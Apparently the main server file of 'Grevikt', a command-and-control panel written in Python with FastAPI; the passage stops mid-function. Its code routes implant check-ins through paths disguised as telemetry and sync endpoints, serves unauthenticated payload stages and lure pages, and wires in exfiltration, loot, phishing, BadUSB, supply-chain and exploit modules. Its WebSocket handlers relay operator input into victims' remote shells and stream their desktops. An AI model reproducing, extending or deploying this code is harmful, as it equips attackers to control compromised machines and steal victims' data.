import asyncio
import logging
import time
from pathlib import Path

from fastapi import FastAPI, Request, WebSocket, WebSocketDisconnect
from fastapi.responses import FileResponse, HTMLResponse, JSONResponse, Response
from fastapi.staticfiles import StaticFiles
from starlette.middleware.gzip import GZipMiddleware
from .listeners import lifespan
from .ip_filter import check_ip as _check_ip
from .sessions import ShellSession, ExfilSession
from .http_utils import request_json
from .auth import decode_access_token
from . import database as _db
from . import session_cookie
from .state import (
    shell_sessions, live_ws_clients, live_ws_users, exfil_events,
    http_sessions_rev, http_shell_inputs, http_shell_outputs,
    http_desktop_viewers, http_desktop_inputs,
    broadcast_live, get_online_operators,
    session_watchers, session_shadow_writers,
    ALL_ADMIN_ROLES, get_role_level,
)
from . import state as _state
from .routes.build import router as build_router
from .routes.delivery import router as delivery_router
from .routes.sessions_routes import router as sessions_router
from .routes.exfil_routes import router as exfil_router
from .routes.badusb import router as badusb_router
from .routes.auth_routes import router as auth_router, settings_router
from .routes.email_routes import router as email_router
from .routes.admin_routes import router as admin_router
from .routes.relay_routes import router as relay_router
from .listeners_ws import router as ws_transport_router
from .listeners_deaddrop import router as deaddrop_router
from .routes.campaign_routes import router as campaign_router
from .routes.loot_routes import router as loot_router
from .routes.audit_routes import router as audit_router
from .routes.event_routes import router as event_router
from .routes.gate_routes import router as gate_router
from .routes.gate_tcp_routes import router as gate_tcp_router
from .routes.showcase_routes import router as showcase_router
from .routes.chat import router as chat_router
from .routes.exploit import router as exploit_router
from .routes.supplychain import router as supplychain_router
from .routes.detection_routes import router as detection_router
from .routes.phish import router as phish_router
from .routes.tls_routes import router as tls_router
from .routes.killswitch_routes import router as killswitch_router
from .routes.gates_routes import router as gates_plan_router
from . import state as _st

from . import log_capture as _log_capture
_log_capture.install()

FRONTEND_DIR = Path(__file__).parent.parent / "frontend"
DIST_DIR     = Path(__file__).parent.parent / "frontend_dist"

app = FastAPI(title="Grevikt", lifespan=lifespan)
app.add_middleware(GZipMiddleware, minimum_size=1024)
log = logging.getLogger("grevikt")


def verify_operator_auth(request: Request) -> bool:
    user = getattr(request.state, "user", None)
    return user is not None and user.get("role") in ALL_ADMIN_ROLES


async def _ws_get_user(ws: WebSocket) -> dict | None:
    token = ws.query_params.get("token", "") or session_cookie.read_access_cookie(ws) or ""
    if not token:
        return None
    data = decode_access_token(token)
    if not data:
        return None
    user = await _db.get_user_by_id(data["sub"])
    if not user:
        return None
    token_tv = data.get("tv", 1)
    user_tv = user.get("token_version", 1) or 1
    if token_tv < user_tv:
        return None
    if user.get("role") not in ALL_ADMIN_ROLES:
        import time as _t
        if user.get("status", "active") in ("disabled", "suspended"):
            return None
        exp = user.get("expires_at")
        if exp and exp < _t.time():
            return None
        if not user.get("email_verified"):
            return None
    if data.get("impersonated_by"):
        user["impersonated_by"] = data["impersonated_by"]
    return user


# The HTTP profile rotates a build over these paths; they all reach /api/report.
IMPLANT_ALIAS_PATHS = ("/api/sync", "/api/telemetry", "/api/v1/collect")


def is_implant_path(path: str) -> bool:
    return (
        path == "/api/report" or
        path in IMPLANT_ALIAS_PATHS or
        path == "/api/rd/frame" or
        path.startswith("/api/config/") or
        path.startswith("/api/shell/") or
        path.startswith("/api/loader/fetch/") or
        path == "/ws" or
        path.startswith("/api/dd/") or
        path.startswith("/api/gate/")
    )


def is_lure_path(path: str) -> bool:
    return (path.startswith("/payload/") or path.startswith("/s/")
            or path.startswith("/cpld/") or path.startswith("/st/"))


AUTH_EXEMPT_PATHS = {"/api/auth/login", "/api/auth/refresh", "/api/auth/logout", "/api/auth/register",
                     "/api/settings/password-policy",
                     "/api/auth/totp/verify",
                     "/api/auth/totp/setup",
                     "/api/auth/totp/enable",
                     "/api/auth/totp/recover",
                     "/api/auth/password-reset/request",
                     "/api/auth/password-reset/confirm",
                     "/api/auth/email/confirm"}

_STAGE_PREFIX = "/api/exploit/stage/"  # one-time unauthenticated payload download


_TOKEN_QUERY_ALLOWED_PREFIXES = (
    "/ws",
    "/api/exfil/",           # inline media display (<img src>, <audio src>, lightbox)
    "/api/admin/audit/export",  # CSV/JSON download opened as browser URL
    "/api/chat/attachments/",   # chat images/files rendered via <img src> or opened as link
)

async def _try_jwt_auth(request: Request) -> dict | None:
    auth_header = request.headers.get("Authorization", "")
    token = None
    source = None
    if auth_header.startswith("Bearer "):
        # Kept for scripts and API keys; the browser panel itself uses cookies.
        token = auth_header[7:]
        source = "bearer"
    elif request.query_params.get("token"):
        path = request.url.path
        if any(path.startswith(p) for p in _TOKEN_QUERY_ALLOWED_PREFIXES):
            token = request.query_params["token"]
            source = "query"
    else:
        # The browser panel authenticates with an HttpOnly cookie, which no
        # script in the page can read.
        token = session_cookie.read_access_cookie(request)
        if token:
            source = "cookie"
    if not token:
        return None
    request.state.auth_source = source
    request.state.auth_raw_token = token
    data = decode_access_token(token)
    if not data:
        return None
    user = await _db.get_user_by_id(data["sub"])
    if not user:
        return None
    token_tv = data.get("tv", 1)
    user_tv = user.get("token_version", 1) or 1
    if token_tv < user_tv:
        return None
    request.state.authenticated = True
    request.state.auth_token_payload = data
    if data.get("impersonated_by"):
        user["impersonated_by"] = data["impersonated_by"]
    return user


import hashlib as _hashlib

API_KEY_SCOPES = {
    "sessions": ["/api/sessions", "/api/shell/"],
    "builds": ["/api/build"],
    "loot": ["/api/loot"],
    "exfil": ["/api/exfil"],
    "admin": ["/api/admin/"],
    "settings": ["/api/settings/", "/api/auth/me"],
}


def _hash_api_key(raw: str) -> str:
    return _hashlib.sha256(raw.encode()).hexdigest()


def _check_apikey_scope(path: str, scopes: list) -> bool:
    if not scopes:
        return True
    for scope in scopes:
        prefixes = API_KEY_SCOPES.get(scope, [])
        for prefix in prefixes:
            if path.startswith(prefix):
                return True
    return False


async def _try_apikey_auth(request: Request) -> dict | None:
    raw_key = request.headers.get("X-API-Key", "")
    if not raw_key:
        return None
    key_hash = _hash_api_key(raw_key)
    # One indexed lookup. The old code loaded every key and compared in Python.
    matched = await _db.get_api_key_by_hash(key_hash)
    if not matched:
        return None
    # A revoked key must stop working at once. This check was missing, so
    # DELETE /api/admin/api-keys/{id} only flagged the row and the key kept
    # full access.
    if matched.get("revoked"):
        return None
    if matched.get("expires_at") and matched["expires_at"] < __import__('time').time():
        return None
    user = await _db.get_user_by_id(matched["user_id"])
    if not user:
        return None
    if user.get("role") not in ALL_ADMIN_ROLES:
        if not await _db.is_license_active(matched["user_id"]):
            return None
        perms = await _db.get_user_permissions(matched["user_id"])
        limit = perms.get("max_api_calls_per_day", 0) if perms else 0
        if limit > 0:
            if not await _db.check_and_increment_api_daily(matched["user_id"], limit):
                return None
    import json
    scopes = json.loads(matched.get("scopes_json", "[]")) if isinstance(matched.get("scopes_json"), str) else (matched.get("scopes_json") or [])
    user["_apikey_id"] = matched["id"]
    user["_apikey_scopes"] = scopes
    asyncio.ensure_future(_db.touch_api_key(matched["id"]))
    return user


@app.middleware("http")
async def operator_gate(request: Request, call_next):
    from .metrics_collector import increment_req_count
    increment_req_count()
    path = request.url.path

    if is_lure_path(path):
        return await call_next(request)

    if is_implant_path(path):
        client_ip = request.client.host if request.client else ""
        is_local = client_ip in ("127.0.0.1", "::1", "0.0.0.0")
        if not is_local and not _state.verify_gate_token(request):
            return Response(status_code=404)
        return await call_next(request)

    if path.startswith("/api/"):
        client_ip = request.client.host if request.client else ""
        allowed, reason = await _check_ip(client_ip)
        if not allowed:
            return JSONResponse({"error": reason}, status_code=403)

    if path in AUTH_EXEMPT_PATHS or path.startswith("/api/auth/invite/"):
        # These paths are exempt from the "must be authenticated" gate, but some
        # of them (TOTP setup/enable) also need the *optional* identity of a
        # logged-in caller. Populate request.state.user when a valid credential
        # is presented, without ever rejecting the request here.
        if path.startswith("/api/auth/totp/"):
            user = await _try_jwt_auth(request)
            if user:
                request.state.user = user
        return await call_next(request)

    # One-time payload stage URLs are self-authenticating — the opaque token IS the credential
    if path.startswith(_STAGE_PREFIX):
        return await call_next(request)

    # Drain mode: reject new operator API requests (admin/owner bypass to allow drain toggle)
    if _state.draining and path.startswith("/api/"):
        drain_user = await _try_jwt_auth(request)
        if not drain_user or drain_user.get("role") not in ALL_ADMIN_ROLES:
            return JSONResponse(
                {"error": "Server is draining — not accepting new requests"},
                status_code=503,
            )

    # Download tickets are self-authenticating — the opaque ticket IS the credential
    if path.startswith("/api/exfil/dl/") or path.startswith("/api/admin/archive/dl/"):
        return await call_next(request)

    if path.startswith("/assets") or path.startswith("/static") or path.startswith("/logo"):
        return await call_next(request)

    user = await _try_jwt_auth(request) or await _try_apikey_auth(request)
    if user:
        if user.get("role") not in ALL_ADMIN_ROLES:
            import time as _t
            status = user.get("status", "active")
            exp = user.get("expires_at")
            if status == "disabled":
                return JSONResponse({"error": "Account disabled"}, status_code=403)
            if status == "suspended":
                return JSONResponse({"error": "Account suspended"}, status_code=403)
            if exp and exp < _t.time():
                return JSONResponse({"error": "Account expired"}, status_code=403)
        request.state.user = user
        if path.startswith("/api/") and user.get("role") not in ALL_ADMIN_ROLES:
            from .server_config import get as _sc_get
            if _sc_get("maintenance_mode"):
                _msg = _sc_get("maintenance_message") or "Server is under maintenance."
                return JSONResponse({"error": _msg, "code": "maintenance"}, status_code=503)
            _impersonated = bool(user.get("impersonated_by"))
            if not user.get("email_verified") and not (_impersonated and path == "/api/admin/impersonate/stop"):
                _email_exempt = ("/api/auth/email/", "/api/auth/me", "/api/auth/logout",
                                 "/api/auth/password", "/api/settings/password-policy")
                if not any(path.startswith(p) or path == p for p in _email_exempt):
                    return JSONResponse(
                        {"error": "Email verification required", "code": "email_required"},
                        status_code=403,
                    )
        if path.startswith("/api/") and user.get("role") not in ALL_ADMIN_ROLES:
            client_ip = request.client.host if request.client else ""
            ip_ok, ip_reason = await _check_ip(client_ip, user["id"])
            if not ip_ok:
                return JSONResponse({"error": ip_reason}, status_code=403)
            if user.get("_apikey_id"):
                if not _check_apikey_scope(path, user["_apikey_scopes"]):
                    return JSONResponse({"error": "API key scope insufficient"}, status_code=403)

            _pw_exempt = ("/api/auth/password", "/api/auth/me", "/api/auth/logout",
                          "/api/settings/password-policy", "/api/exploit/status")
            _pw_exempt_prefix = ("/api/auth/email/",)
            _imp_stop = bool(user.get("impersonated_by")) and path == "/api/admin/impersonate/stop"
            if not _imp_stop and path not in _pw_exempt and not any(path.startswith(p) for p in _pw_exempt_prefix):
                needs_change = user.get("force_password_change")
                if not needs_change:
                    from .password_policy import get_policy as _gp, is_password_expired as _ipe
                    _pol = await _gp()
                    needs_change = _ipe(user, _pol)
                if needs_change:
                    return JSONResponse({"error": "Password change required",
                                         "code": "password_change_required"}, status_code=403)

        response = await call_next(request)
        # The access cookie is the session: slide it forward while the operator
        # is active, otherwise a 15-minute token forces a re-login mid-shift.
        if getattr(request.state, "auth_source", None) == "cookie":
            from .server_config import get_token_expiry as _gte
            _ae, _ = await _gte()
            session_cookie.refresh_access_cookie(
                request, response, getattr(request.state, "auth_token_payload", None), _ae, user)
        return response

    if path == "/" or not path.startswith("/api/"):
        return await call_next(request)

    return JSONResponse({"error": "Not authenticated"}, status_code=401)


# The panel ships one bundled script and its own CSS, so everything can stay on
# 'self'. Inline styles are needed because Svelte injects scoped <style> blocks.
# The two tile hosts serve the map on the recon tab and use workers from blob:.
CONTENT_SECURITY_POLICY = "; ".join([
    "default-src 'self'",
    "script-src 'self'",
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: blob: https://basemaps.cartocdn.com https://demotiles.maplibre.org",
    "media-src 'self' data: blob:",
    "font-src 'self' data:",
    "connect-src 'self' ws: wss: https://basemaps.cartocdn.com https://demotiles.maplibre.org",
    "worker-src 'self' blob:",
    "child-src 'self' blob:",
    "object-src 'none'",
    "base-uri 'self'",
    "form-action 'self'",
    "frame-ancestors 'none'",
])


@app.middleware("http")
async def request_id_middleware(request: Request, call_next):
    """Give every request an id, put it in the header and in each log line."""
    from .logging_setup import new_request_id, set_request_id, reset_request_id
    rid = request.headers.get("X-Request-Id") or new_request_id()
    token = set_request_id(rid)
    started = time.perf_counter()
    try:
        response = await call_next(request)
    except Exception:
        log.exception("%s %s failed", request.method, request.url.path)
        raise
    finally:
        reset_request_id(token)
    elapsed_ms = (time.perf_counter() - started) * 1000
    response.headers["X-Request-Id"] = rid
    if not request.url.path.startswith(("/assets/", "/favicon")):
        log.info("%s %s -> %s %.0fms", request.method, request.url.path,
                 response.status_code, elapsed_ms)
    response.headers["Server-Timing"] = f"app;dur={elapsed_ms:.0f}"
    return response


@app.middleware("http")
async def security_headers(request: Request, call_next):
    response = await call_next(request)
    # Delivery pages carry their own inline script (button handler, clipboard
    # copy). The app policy blocks inline script, so these pages get their own.
    if request.url.path.startswith("/dl/"):
        response.headers["Content-Security-Policy"] = (
            "default-src 'self'; script-src 'self' 'unsafe-inline'; "
            "style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; "
            "frame-ancestors 'none'"
        )
    else:
        response.headers["Content-Security-Policy"] = CONTENT_SECURITY_POLICY
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-Frame-Options"] = "DENY"
    response.headers["Referrer-Policy"] = "no-referrer"
    response.headers["Permissions-Policy"] = "camera=(), microphone=(), geolocation=()"
    response.headers["Strict-Transport-Security"] = "max-age=63072000; includeSubDomains"
    return response


from .database import ADMIN_USERNAME
print(f"[+] Admin account: {ADMIN_USERNAME}")

FRONTEND_PUBLIC = Path(__file__).parent.parent / "frontend" / "public"
if FRONTEND_PUBLIC.exists():
    app.mount("/logo", StaticFiles(directory=str(FRONTEND_PUBLIC / "logo")), name="logo")
    print(f"[+] Serving static files from: {FRONTEND_PUBLIC}")

FRONTEND_STATIC = FRONTEND_DIR / "static"
if FRONTEND_STATIC.exists():
    app.mount("/static", StaticFiles(directory=str(FRONTEND_STATIC)), name="static")

if DIST_DIR.exists():
    _assets_dir = DIST_DIR / "assets"
    if _assets_dir.exists():
        # Vite output uses content hashes in filenames — safe to cache forever
        class _CachedStaticFiles(StaticFiles):
            async def get_response(self, path, scope):
                r = await super().get_response(path, scope)
                r.headers["Cache-Control"] = "public, max-age=31536000, immutable"
                return r
        app.mount("/assets", _CachedStaticFiles(directory=str(_assets_dir)), name="dist_assets")
    _help_dir = DIST_DIR / "help"
    if _help_dir.exists():
        app.mount("/help", StaticFiles(directory=str(_help_dir)), name="dist_help")

app.include_router(auth_router)
app.include_router(email_router, prefix="/api/auth")
app.include_router(settings_router)
app.include_router(admin_router)
app.include_router(build_router)
app.include_router(delivery_router)
app.include_router(sessions_router)
app.include_router(exfil_router)
app.include_router(badusb_router)
app.include_router(relay_router)
app.include_router(ws_transport_router)
app.include_router(deaddrop_router)
app.include_router(campaign_router)
app.include_router(loot_router)
app.include_router(audit_router)
app.include_router(event_router)
app.include_router(gate_router)
app.include_router(gate_tcp_router)
app.include_router(showcase_router)
app.include_router(chat_router)
app.include_router(exploit_router)
app.include_router(supplychain_router)
app.include_router(detection_router)
app.include_router(phish_router)
app.include_router(tls_router)
app.include_router(killswitch_router)
app.include_router(gates_plan_router)


@app.get("/api/settings")
async def get_settings(request: Request):
    if not verify_operator_auth(request):
        return Response(status_code=403)
    return {
        "decoy_url":    _state.DECOY_URL,
    }


@app.post("/api/settings")
async def update_settings(request: Request):
    if not verify_operator_auth(request):
        return Response(status_code=403)
    body = await request_json(request)
    if "decoy_url" in body:
        _state.DECOY_URL = body["decoy_url"]
    return {"ok": True}


@app.get("/api/operators/online")
async def operators_online():
    return get_online_operators()


@app.get("/api/announcements")
async def get_active_announcements(request: Request):
    from backend import database as _db
    from backend.state import get_request_user_id
    user_id = get_request_user_id(request)
    return await _db.get_announcements(active_only=True, exclude_user_id=user_id, for_user_id=user_id)


@app.post("/api/announcements/{ann_id}/dismiss")
async def dismiss_user_announcement(ann_id: str, request: Request):
    from backend import database as _db
    from backend.state import get_request_user_id
    from fastapi import HTTPException
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(status_code=401)
    await _db.dismiss_announcement_for_user(user_id, ann_id)
    return {"ok": True}


@app.get("/", response_class=FileResponse)
async def root():
    if DIST_DIR.exists() and (DIST_DIR / "index.html").exists():
        return FileResponse(
            str(DIST_DIR / "index.html"),
            headers={"Cache-Control": "no-cache, no-store, must-revalidate"},
        )
    idx = FRONTEND_DIR / "index.html"
    if idx.exists():
        return HTMLResponse(idx.read_text())
    from fastapi import HTTPException
    raise HTTPException(404, "Frontend not built")


_ROOT_STATIC_EXTS = {".ico", ".png", ".jpg", ".jpeg", ".svg", ".webp", ".txt", ".webmanifest"}

@app.get("/logo.png", include_in_schema=False)
async def logo_png():
    p = DIST_DIR / "logo.png"
    if p.is_file():
        return FileResponse(str(p), media_type="image/png")
    from fastapi import HTTPException; raise HTTPException(404)

@app.get("/favicon.ico", include_in_schema=False)
async def favicon_ico():
    p = DIST_DIR / "favicon.ico"
    if p.is_file():
        return FileResponse(str(p), media_type="image/x-icon")
    from fastapi import HTTPException; raise HTTPException(404)

@app.get("/favicon-32.png", include_in_schema=False)
async def favicon_32():
    p = DIST_DIR / "favicon-32.png"
    if p.is_file():
        return FileResponse(str(p), media_type="image/png")
    from fastapi import HTTPException; raise HTTPException(404)

@app.get("/favicon-16.png", include_in_schema=False)
async def favicon_16():
    p = DIST_DIR / "favicon-16.png"
    if p.is_file():
        return FileResponse(str(p), media_type="image/png")
    from fastapi import HTTPException; raise HTTPException(404)

@app.get("/icon-192.png", include_in_schema=False)
async def icon_192():
    p = DIST_DIR / "icon-192.png"
    if p.is_file():
        return FileResponse(str(p), media_type="image/png")
    from fastapi import HTTPException; raise HTTPException(404)

@app.get("/healthz")
async def healthz():
    """Liveness/readiness check reporting DB reachability, drain state, and active listeners."""
    db_ok = False
    try:
        conn = await _db.get_db()
        await conn.execute_fetchall("SELECT 1")
        db_ok = True
    except Exception:
        db_ok = False

    status = "ok"
    code = 200
    if not db_ok:
        status = "degraded"
        code = 503
    elif _state.draining:
        status = "draining"
        code = 503

    return JSONResponse(
        {
            "status": status,
            "db": "ok" if db_ok else "error",
            "listeners": len(_state.active_listeners),
        },
        status_code=code,
    )


@app.get("/{filename}")
async def root_static(filename: str):
    from fastapi import HTTPException
    p = (DIST_DIR / filename).resolve()
    if p.parent == DIST_DIR.resolve() and p.is_file() and p.suffix in _ROOT_STATIC_EXTS:
        return FileResponse(str(p))
    raise HTTPException(404)


@app.websocket("/ws/live")
async def ws_live(ws: WebSocket):
    ws_user = await _ws_get_user(ws)
    if not ws_user:
        await ws.close(code=1008)
        return

    user_id = ws_user["id"]
    admin = ws_user.get("role") in ALL_ADMIN_ROLES

    await ws.accept()
    live_ws_clients.add(ws)
    live_ws_users[ws] = ws_user
    try:
        await broadcast_live({"type": "operator_join", "id": user_id,
                              "username": ws_user.get("username", "")})
        await ws.send_json({"type": "operators_online", "operators": get_online_operators()})
        sessions_payload = [
            {"type": "session_new", "id": s.id, "addr": s.addr, "ts": s.connected_at}
            for s in shell_sessions.values()
            if admin or getattr(s, "user_id", None) == user_id
        ]
        for sp in sessions_payload:
            await ws.send_json(sp)
        for ev in exfil_events[-50:]:
            if admin or _state._event_owner_uid(ev) == user_id:
                await ws.send_json(ev)
        while True:
            await ws.receive_text()
    except (WebSocketDisconnect, Exception):
        pass
    finally:
        live_ws_clients.discard(ws)
        live_ws_users.pop(ws, None)
        await broadcast_live({"type": "operator_leave", "id": user_id,
                              "username": ws_user.get("username", ""),
                              "operators": get_online_operators()})


@app.websocket("/ws/shell/{session_id}")
async def ws_shell(ws: WebSocket, session_id: str):
    ws_user = await _ws_get_user(ws)
    if not ws_user:
        await ws.close(code=1008)
        return

    await ws.accept()

    session = shell_sessions.get(session_id)
    if session is None:
        await ws.send_json({"type": "error", "msg": "Session not found"})
        await ws.close()
        return

    if ws_user.get("role") not in ALL_ADMIN_ROLES:
        if getattr(session, "user_id", None) != ws_user["id"]:
            await ws.send_json({"type": "error", "msg": "Session not found"})
            await ws.close()
            return

    if isinstance(session, ShellSession):
        s_reader = session.reader
        s_writer = session.writer
        s_done   = session.done
    elif isinstance(session, ExfilSession) and session.shell_reader:
        s_reader = session.shell_reader
        s_writer = session.shell_writer
        s_done   = session.shell_done
    elif isinstance(session, ExfilSession) and getattr(session, "shell_output_queue", None) is not None:
        # Multiplexed shell: I/O travels over the existing exfil TCP channel
        outq = session.shell_output_queue
        await ws.send_bytes(b"[shell connected - multiplexed over TCP]\r\n")

        from .state import exfil_cmd_writers

        async def mux_to_ws():
            try:
                while True:
                    data = await outq.get()
                    if data is None:
                        break
                    await ws.send_bytes(data)
            except (asyncio.CancelledError, Exception):
                pass

        async def ws_to_mux():
            try:
                addr = getattr(session, "addr", "")
                while True:
                    msg = await ws.receive()
                    data = b""
                    if "bytes" in msg and msg["bytes"]:
                        data = msg["bytes"]
                    elif "text" in msg and msg["text"]:
                        data = msg["text"].encode("utf-8", errors="replace")
                    if not data:
                        continue
                    payload = b"<<<CMD:shell_input:" + data + b">>>\n"
                    w = exfil_cmd_writers.get(addr)
                    if w:
                        try:
                            w.write(payload)
                            await w.drain()
                        except Exception:
                            pass
            except (WebSocketDisconnect, asyncio.CancelledError, Exception):
                pass

        t_out = asyncio.create_task(mux_to_ws())
        t_in  = asyncio.create_task(ws_to_mux())
        _done, _pending = await asyncio.wait([t_out, t_in], return_when=asyncio.FIRST_COMPLETED)
        for _t in _pending:
            _t.cancel()
            try:
                await _t
            except asyncio.CancelledError:
                pass
        try:
            await ws.close()
        except Exception:
            pass
        return
    elif isinstance(session, ExfilSession) and getattr(session, "via", None) == "http":
        sid = http_sessions_rev.get(session_id)
        if not sid:
            await ws.send_json({"type": "error", "msg": "HTTP shell session is not mapped"})
            await ws.close()
            return

        inq = http_shell_inputs.setdefault(sid, [])
        outq = http_shell_outputs.setdefault(sid, asyncio.Queue())
        await ws.send_bytes(b"[http shell ready]\r\n")

        async def _broadcast_watchers_http(sid: str, data: bytes):
            dead = []
            for w in session_watchers.get(sid, set()):
                try:
                    await w.send_bytes(data)
                except Exception:
                    dead.append(w)
            for w in dead:
                session_watchers.get(sid, set()).discard(w)

        async def http_to_ws():
            try:
                while True:
                    data = await outq.get()
                    if data is None:
                        break
                    await ws.send_bytes(data)
                    await _broadcast_watchers_http(session_id, data)
            except (asyncio.CancelledError, Exception):
                pass

        async def ws_to_http():
            try:
                while True:
                    msg = await ws.receive()
                    data = b""
                    if "bytes" in msg and msg["bytes"]:
                        data = msg["bytes"]
                    elif "text" in msg and msg["text"]:
                        data = msg["text"].encode("utf-8", errors="replace")
                    if not data:
                        continue
                    text = data.decode("utf-8", errors="replace")
                    if text in ("\x03", "\x04"):
                        continue
                    echo = text if text.endswith(("\n", "\r")) else text + "\r\n"
                    await ws.send_bytes(("> " + echo).encode("utf-8", errors="replace"))
                    await _broadcast_watchers_http(session_id, ("> " + echo).encode("utf-8", errors="replace"))
                    inq.append(text)
            except (WebSocketDisconnect, asyncio.CancelledError, Exception):
                pass

        t_out = asyncio.create_task(http_to_ws())
        t_in = asyncio.create_task(ws_to_http())
        done, pending = await asyncio.wait([t_out, t_in], return_when=asyncio.FIRST_COMPLETED)
        for t in pending:
            t.cancel()
            try:
                await t
            except asyncio.CancelledError:
                pass
        try:
            await ws.close()
        except Exception:
            pass
        return
    else:
        await ws.send_json({"type": "error", "msg": "No shell connection on this session. Click CONNECT SHELL first."})
        await ws.close()
        return

    async def _broadcast_to_watchers(sid: str, data: bytes):
        dead = []
        for w in session_watchers.get(sid, set()):
            try:
                await w.send_bytes(data)
            except Exception:
                dead.append(w)
        for w in dead:
            session_watchers.get(sid, set()).discard(w)

    async def tcp_to_ws():
        tcp_closed = False
        try:
            while True:
                data = await s_reader.read(4096)
                if not data:
                    tcp_closed = True
                    break
                await ws.send_bytes(data)
                await _broadcast_to_watchers(session_id, data)
        except (asyncio.CancelledError, Exception):
            pass
        finally:
            # For ShellSession, only signal done when the TCP side actually closed.
            # WS disconnect (cancellation) must NOT remove the session so CONNECT works again.
            if not isinstance(session, ShellSession) or tcp_closed:
                s_done.set()
            try:
                await ws.send_json({"type": "shell_closed"})
            except Exception:
                pass
            for w in list(session_watchers.get(session_id, set())):
                try:
                    await w.send_json({"type": "shell_closed"})
                except Exception:
                    pass

    async def ws_to_tcp():
        try:
            while True:
                msg = await ws.receive()
                raw = b""
                if "bytes" in msg and msg["bytes"]:
                    raw = msg["bytes"]
                elif "text" in msg and msg["text"]:
                    raw = msg["text"].encode("utf-8", errors="replace")
                if raw:
                    s_writer.write(raw)
                    await s_writer.drain()
                    await _broadcast_to_watchers(session_id, b"\x1b[33m" + raw + b"\x1b[0m")
        except (WebSocketDisconnect, asyncio.CancelledError, Exception):
            pass

    if isinstance(session, ShellSession):
        session.ws_active = True

    t_tcp = asyncio.create_task(tcp_to_ws())
    t_ws  = asyncio.create_task(ws_to_tcp())

    done, pending = await asyncio.wait([t_tcp, t_ws], return_when=asyncio.FIRST_COMPLETED)
    for t in pending:
        t.cancel()
        try:
            await t
        except asyncio.CancelledError:
            pass

    if isinstance(session, ShellSession):
        session.ws_active = False

    try:
        await ws.close()
    except Exception:
        pass


@app.websocket("/ws/watch/{session_id}")
async def ws_watch(ws: WebSocket, session_id: str):
    ws_user = await _ws_get_user(ws)
    if not ws_user or get_role_level(ws_user.get("role", "user")) < get_role_level("operator"):
        await ws.close(code=1008)
        return

    await ws.accept()

    session = shell_sessions.get(session_id)
    if session is None:
        await ws.send_json({"type": "error", "msg": "Session not found"})
        await ws.close()
        return

    watchers = session_watchers.setdefault(session_id, set())
    watchers.add(ws)
    await ws.send_json({"type": "watch_started", "session_id": session_id, "mode": "watch"})

    from .audit import log_action
    await log_action(ws_user["id"], "session_watch",
                     {"session_id": session_id, "mode": "watch"}, session_id=session_id)

    try:
        while True:
            msg = await ws.receive()
            if msg.get("type") == "websocket.disconnect":
                break
    except (WebSocketDisconnect, asyncio.CancelledError, Exception):
        pass
    finally:
        watchers.discard(ws)
        if not watchers:
            session_watchers.pop(session_id, None)
        try:
            await ws.close()
        except Exception:
            pass


@app.websocket("/ws/shadow/{session_id}")
async def ws_shadow(ws: WebSocket, session_id: str):
    ws_user = await _ws_get_user(ws)
    if not ws_user or get_role_level(ws_user.get("role", "user")) < get_role_level("operator"):
        await ws.close(code=1008)
        return

    await ws.accept()

    session = shell_sessions.get(session_id)
    if session is None:
        await ws.send_json({"type": "error", "msg": "Session not found"})
        await ws.close()
        return

    watchers = session_watchers.setdefault(session_id, set())
    watchers.add(ws)
    shadows = session_shadow_writers.setdefault(session_id, set())
    shadows.add(ws)
    await ws.send_json({"type": "watch_started", "session_id": session_id, "mode": "shadow"})

    from .audit import log_action
    await log_action(ws_user["id"], "session_shadow",
                     {"session_id": session_id, "mode": "shadow"}, session_id=session_id)

    if isinstance(session, ShellSession):
        s_writer = session.writer
    elif isinstance(session, ExfilSession) and session.shell_writer:
        s_writer = session.shell_writer
    elif isinstance(session, ExfilSession) and getattr(session, "via", None) == "http":
        sid = http_sessions_rev.get(session_id)
        inq = http_shell_inputs.get(sid, []) if sid else None
        try:
            while True:
                msg = await ws.receive()
                raw = b""
                if "bytes" in msg and msg["bytes"]:
                    raw = msg["bytes"]
                elif "text" in msg and msg["text"]:
                    raw = msg["text"].encode("utf-8", errors="replace")
                if raw and inq is not None:
                    inq.append(raw.decode("utf-8", errors="replace"))
        except (WebSocketDisconnect, asyncio.CancelledError, Exception):
            pass
        finally:
            watchers.discard(ws)
            shadows.discard(ws)
            if not watchers:
                session_watchers.pop(session_id, None)
            if not shadows:
                session_shadow_writers.pop(session_id, None)
            try:
                await ws.close()
            except Exception:
                pass
        return
    else:
        await ws.send_json({"type": "error", "msg": "No shell writer available"})
        watchers.discard(ws)
        shadows.discard(ws)
        await ws.close()
        return

    try:
        while True:
            msg = await ws.receive()
            raw = b""
            if "bytes" in msg and msg["bytes"]:
                raw = msg["bytes"]
            elif "text" in msg and msg["text"]:
                raw = msg["text"].encode("utf-8", errors="replace")
            if raw:
                s_writer.write(raw)
                await s_writer.drain()
    except (WebSocketDisconnect, asyncio.CancelledError, Exception):
        pass
    finally:
        watchers.discard(ws)
        shadows.discard(ws)
        if not watchers:
            session_watchers.pop(session_id, None)
        if not shadows:
            session_shadow_writers.pop(session_id, None)
        try:
            await ws.close()
        except Exception:
            pass


@app.websocket("/ws/desktop/{session_id}")
async def ws_desktop(ws: WebSocket, session_id: str):
    ws_user = await _ws_get_user(ws)
    if not ws_user:
        await ws.close(code=1008)
        return

    await ws.accept()

    session = shell_sessions.get(session_id)
    if not session:
        await ws.send_json({"type": "error", "msg": "Session not found"})
        await ws.close()
        return

    if ws_user.get("role") not in ALL_ADMIN_ROLES:
        if getattr(session, "user_id", None) != ws_user["id"]:
            await ws.send_json({"type": "error", "msg": "Session not found"})
            await ws.close()
            return

    is_http = getattr(session, "via", "") == "http"

    if is_http:
        viewers = http_desktop_viewers.setdefault(session_id, set())
        viewers.add(ws)
        try:
            while True:
                msg = await ws.receive()
                if "text" in msg and msg["text"]:
                    http_desktop_inputs.setdefault(session_id, []).append(msg["text"])
        except (WebSocketDisconnect, asyncio.CancelledError, Exception):
            pass
        finally:
            viewers.discard(ws)
        return

    if not isinstance(session, ExfilSession) or not session.desktop_reader:
        await ws.send_json({"type": "error", "msg": "No desktop stream on this session"})
        await ws.close()
        return

    d_reader = session.desktop_reader
    d_writer = session.desktop_writer
    d_done = session.desktop_done

    async def tcp_to_ws():
        try:
            while True:
                hdr = await d_reader.readexactly(4)
                frame_size = int.from_bytes(hdr, "big")
                if frame_size < 8 or frame_size > 10 * 1024 * 1024:
                    break
                data = await d_reader.readexactly(frame_size)
                await ws.send_bytes(data)
        except (asyncio.CancelledError, asyncio.IncompleteReadError, Exception):
            pass
        finally:
